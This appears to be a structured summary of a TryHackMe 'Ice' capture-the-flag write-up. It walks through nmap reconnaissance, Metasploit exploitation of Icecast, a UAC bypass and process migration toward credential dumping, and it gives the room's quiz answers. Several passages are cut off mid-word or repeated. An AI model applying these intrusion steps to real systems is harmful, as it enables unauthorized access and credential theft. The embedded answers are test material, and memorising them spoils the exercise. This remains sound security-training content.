# Ice

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-59F3F9B40A3ABF19`
> Repository: Aymwvn/CTF-Writeups
> Original path: misc/thm_ice/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_ice/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** TryHackMe
**Difficulty:** medium

## Description

Goal: find out what's actually running on the target before touching anything.

## Concept

Reproduce the documented solution for Ice and recover the flag.

## Objective

Reproduce the documented solution for Ice and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 12/12 snippets parsed; none executed.

## Indicators

- Full port + service + OS scan
- Targeted script scan
- Finding and configuring the Metasploit module
- Finding and configuring the Metasploit module (command 2)

## Tools

nmap, file

## Phases

### recon: Full port + service + OS scan

What each flag does: sS — SYN scan ("half-open" scan). Sends a SYN packet and reads the response without completing the full TCP handshake — faster and quieter than a full connect scan. sV — version detection. Doesn't just say a port is open, tries to identify *what software* is listening and its version. O — OS fingerprinting. Compares subtle quirks in how the target's TCP/IP stack responds to guess the operating system. Result: 10 open ports, most of them standard Windows networking services (

```bash
nmap -sS -sV -O {target_ip}
```

**Expected:** output above.

### recon: Targeted script scan

sC runs Nmap's default script set — a collection of safe, non-intrusive scripts that pull extra detail: service banners, SMB configuration, hostname, clock skew, and more. This scan confirmed the OS in more detail (Windows 7 Professional 7601, Service Pack 1) and — critically — revealed the machine's NetBIOS computer name. Q: What service did nmap identify as running on port 8000? (First word of this service) A: Icecast Q: What does Nmap identify as the hostname of the machine? (All caps) A: DAR

```bash
nmap -sC {target_ip}
```

**Expected:** revealed the machine's NetBIOS computer name.

### analysis: Finding and configuring the Metasploit module

msfconsole launches Metasploit's interactive console. search looks through Metasploit's entire module database by keyword — here, filtering for anything related to "icecast." Q: What is the full path (starting with exploit) for the exploitation module? A: exploit/windows/http/icecast_header Selected it with use 0 (index shortcut) — same as typing the full path. Then ran show options to see what the module needs configured before it can run. Q: What is the only required setting which currently is

```bash
msfconsole
search icecast
```

**Expected:** show options to see what the module needs configured before it can run.

### analysis: Finding and configuring the Metasploit module (command 2)

msfconsole launches Metasploit's interactive console. search looks through Metasploit's entire module database by keyword — here, filtering for anything related to "icecast." Q: What is the full path (starting with exploit) for the exploitation module? A: exploit/windows/http/icecast_header Selected it with use 0 (index shortcut) — same as typing the full path. Then ran show options to see what the module needs configured before it can run. Q: What is the only required setting which currently is

```bash
set RHOSTS {target_ip}
set LHOST {target_ip}
exploit
```

**Expected:** show options to see what the module needs configured before it can run.

### analysis: Checking who we landed as

Lists every running process on the target, including which user owns each one. Q: What user was running that Icecast process? A: Dark — a standard (non-admin) local user, not SYSTEM or Administrator.

```bash
ps
```

### recon: Basic system recon

Q: What build of Windows is the system? A: 7601 Q: What is the architecture of the process we're running? A: x64 *(the OS itself is x64, even though the meterpreter payload running inside the exploited process is x86 — visible in the Meterpreter : x86/windows line)*

```bash
sysinfo
```

### privilege_escalation: Finding a privilege escalation path

This module doesn't exploit anything by itself — it checks the target against Metasploit's entire library of known local privilege escalation exploits and reports which ones the target's patch level appears vulnerable to. Genuinely useful because manually checking dozens of CVEs one by one would take forever. Q: What is the full path (starting with exploit/) for the first returned exploit? A: exploit/windows/local/bypassuac_eventvwr What a UAC bypass actually does: User Account Control (UAC) is

```bash
run post/multi/recon/local_exploit_suggester
```

### privilege_escalation: Backgrounding the session and configuring the privesc exploit

background (or Ctrl+Z) drops the current meterpreter session back to the msfconsole prompt *without killing it* — the session stays alive, just parked, so a different module can be configured and pointed at it. Q: What is the name of the option for setting the session to use? A: SESSION Q: What is the name of the option we need to set for our listener IP once the session is set? A: LHOST The output confirms the logic step by step: checks UAC is enabled → confirms Dark is part of the Administrato

```bash
background
use exploit/windows/local/bypassuac_eventvwr
show options
```

### privilege_escalation: Backgrounding the session and configuring the privesc exploit (command 2)

background (or Ctrl+Z) drops the current meterpreter session back to the msfconsole prompt *without killing it* — the session stays alive, just parked, so a different module can be configured and pointed at it. Q: What is the name of the option for setting the session to use? A: SESSION Q: What is the name of the option we need to set for our listener IP once the session is set? A: LHOST The output confirms the logic step by step: checks UAC is enabled → confirms Dark is part of the Administrato

```bash
set session 1
set LHOST {target_ip}
run
```

### privilege_escalation: Backgrounding the session and configuring the privesc exploit (command 3)

background (or Ctrl+Z) drops the current meterpreter session back to the msfconsole prompt *without killing it* — the session stays alive, just parked, so a different module can be configured and pointed at it. Q: What is the name of the option for setting the session to use? A: SESSION Q: What is the name of the option we need to set for our listener IP once the session is set? A: LHOST The output confirms the logic step by step: checks UAC is enabled → confirms Dark is part of the Administrato

```bash
getprivs
```

### analysis: Finding a process to "live in"

Even with an elevated token, meterpreter's *own* process may not have the exact same permission context as sensitive system services like lsass.exe (Local Security Authority Subsystem Service — the process responsible for authentication on Windows, and the thing credential-dumping tools ultimately need to read from). Q: What's the name of the printer service? A: spoolsv.exe Why this specific process: it needs to (1) run as NT AUTHORITY\SYSTEM — matching what lsass needs, (2) be the same architec

```bash
ps
```

### analysis: Finding a process to "live in" (command 2)

Even with an elevated token, meterpreter's *own* process may not have the exact same permission context as sensitive system services like lsass.exe (Local Security Authority Subsystem Service — the process responsible for authentication on Windows, and the thing credential-dumping tools ultimately need to read from). Q: What's the name of the printer service? A: spoolsv.exe Why this specific process: it needs to (1) run as NT AUTHORITY\SYSTEM — matching what lsass needs, (2) be the same architec

```bash
migrate -N spoolsv.exe
getuid
```

## Lessons Learned

- An unusual open port is worth researching before anything else. Icecast on port 8000 immediately stood out precisely *because* it isn't a stock Windows service — non-default services are disproportionately likely to be outdated, misconfigured, or the actual intended entry point on a lab box.
- CVSS sub-scores tell a more useful story than the headline number. The overall 7.5 score is useful for prioritization, but the separate Impact vs. Exploitability breakdown explains *why* — high impact (memory corruption → code execution) even though exploitability is moderate.
- local_exploit_suggester is a force multiplier, not a shortcut around understanding. It found the UAC bypass instantly, but understanding *why* bypassuac_eventvwr specifically worked (registry auto-elevation trust + Dark already being in the Administrators group) is what makes this reusable knowledge
- Migrating into the "right" process matters, not just any elevated one. SYSTEM-level meterpreter access alone wasn't enough to dump credentials cleanly — matching lsass's architecture and choosing a resilient, auto-restarting process (spoolsv.exe) made the credential dump both possible and safe to at
- Plaintext credentials in memory are usually a legacy-protocol artifact, not a "hack." WDigest caching the plaintext password is a known Windows behavior on older/unpatched systems — a strong practical argument for why disabling WDigest and patching is a real, meaningful defensive control.
- Post-exploitation capability goes well beyond "get a shell." Task 6's command set (screen sharing, mic recording, timestomp, golden tickets) is a good reminder of how much scope a fully escalated Windows session actually has — and why access controls, monitoring, and patching all matter well past th

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `misc/thm_ice/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_ice/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
